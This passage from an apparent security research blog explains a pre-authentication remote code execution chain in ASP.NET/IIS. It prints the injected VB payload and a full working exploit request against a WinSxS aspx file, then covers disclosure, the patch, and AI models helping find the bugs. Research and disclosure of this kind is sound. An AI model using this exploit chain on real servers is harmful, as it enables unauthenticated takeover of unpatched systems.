Now let's combine everything we know. The question becomes - does any `aspx` file on disk in a standard install compile as VB.NET? The answer is yes, and it's almost by accident. Every standard Windows installation has a bunch of `aspx` files under this system path `WinSxS`. Here is an example:

```
C:\Windows\WinSxS\x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b\default.aspx
```

The path may look long and random, but in reality it very rarely changes, only changing a few times in the past 8 years. Thus the set of paths an attacker needs to enumerate is vanishingly small. These `aspx` files are not real executable files, and were not intended to ever be executed directly. It's actually a file compressed in the DCS format. Opening it in a hex editor reveals it starts with the bytes `DCS\x01`.

This is where ASP.NET's default behavior kicks in. It sees a page that lacks a language declaration, so it assumes it's written in VB. Therefore, according to the compiler, it's just a long string of binary data that's to be emitted directly to the page as HTML.

There is one more hurdle we have to overcome. To use the colon trick, we have to use Gadget B to place `\..\` sequences in the path info. Unlike the triple-dot traversal, this makes some internal ASP.NET functions unhappy. Upon normalization of `PathInfo`, ASP.NET will realize that we are traversing outside the root directory and throw an exception:

```css
HttpException: Cannot use a leading .. to exit above the top directory.
   at System.Web.Util.UrlPath.ReduceVirtualPath(String path)
   at System.Web.VirtualPath.Create(String virtualPath, VirtualPathOptions options)
   at System.Web.HttpRequest.get_PathInfoObject()
   at System.Web.HttpRequest.get_PathInfo()
   at System.Web.Script.Services.RestHandlerFactory.IsRestMethodCall(HttpRequest request)
   at System.Web.Handlers.ScriptModule.OnPostAcquireRequestState(Object sender, EventArgs eventArgs)
```

Lucky for us, despite the exception, the page code is both compiled and instantiated before the exception is thrown:

```java
// System.Web  PageHandlerFactory.GetHandlerHelper
Page page = BuildManager.CreateInstanceFromVirtualPath(
    virtualPath, typeof(Page), context, true) as Page;

// BuildManager.CreateInstanceFromVirtualPath
ITypedWebObjectFactory factory = GetVirtualPathObjectFactory(virtualPath, context, allowCrossApp);
...
obj = factory.CreateInstance();        // New ASP.<page type>()
```

Anything that runs as a side effect of `New` runs before the exception. In.NET that means a type initializer: VB's `Shared Sub New`, which compiles to `.cctor` and runs once, the first time the type is touched. Thus, injecting a shared sub will mean it runs before the fatal exception. Some VB-fu is required to comment out later declarations of the shared sub. Some clanking later and we get our final injected payload:

```powershell
:”,1)
#If P=0
End Sub
Shared Sub New
Dim r=HttpContext.Current.Response
r.Headers(“X-Marker”)=“hackedhacked”
r.End
End Sub
Sub R(__ctrl)
#Const P=1
#EndIf
'
```

The final payload is what's shown at the top of the blog, and combines every gadget and trick we talked about:

```yaml
GET /(X(A))/:%E2%80%9D,1)%E2%80%A8%23If%20P=0%E2%80%A8End%20Sub%E2%80%A8Shared%20Sub%20New%E2%80%A8Dim%20r=HttpContext.Current.Response%E2%80%A8r.Headers(%E2%80%9CX-Marker%E2%80%9D)=%E2%80%9Chackedhacked%E2%80%9D%E2%80%A8r.End%E2%80%A8End%20Sub%E2%80%A8Sub%20R(__ctrl)%E2%80%A8%23Const%20P=1%E2%80%A8%23EndIf%E2%80%A8'/.../.../.../.../.../.../.../.../Windows/WinSxS/x86_netfx4-aspnet_webadmin_b03f5f7f11d50a3a_4.0.15920.100_none_e62aa92153a1f37b/default.aspx/ssssssssssssssssssssssssssssssssssssssssss/..?\..\..\..\..\..\..\..\..\..\..\..\..\..\..?x HTTP/1.1
Host: 10.37.129.3
Connection: close

...

HTTP/1.1 200 OK
Cache-Control: private
Server: Microsoft-IIS/10.0
X-Marker: hackedhacked
X-AspNet-Version: 4.0.30319
X-Powered-By: ASP.NET
Date: Thu, 26 Nov 2026 08:46:00 GMT
Connection: close
Content-Length: 0
```

### Aftermath

In conjunction with OpenAI, we did a shared disclsoure to Microsoft on Wednesday, December 2nd. Microsoft was excellent to work with and released a patch on Tuesday, December 8. The issues were assigned CVE-2026-142748.

### Lessons

Discovering this bug was quite surreal for me. I never expected that a logic-only preauth RCE would exist on a web server in 2026. The journey to discover and chain all these gadgets was heavily AI-assisted. The gap between what Sol and Astra were able to discover, I think, was emblematic of the increasing capabilities of large LLMs in the cybersecurity space; there are still a lot of bugs which are shallow enough for both models to breeze through, so it's interesting to find a target where there is such a clear separation. Nevertheless, these models did still require a lot of handholding from me - guidance on where to look and where not to look, and how to best chain the findings into an RCE. This shows that a strong vulnerability research background and strong fundamentals are still crucial to squeezing the most out of these new models.
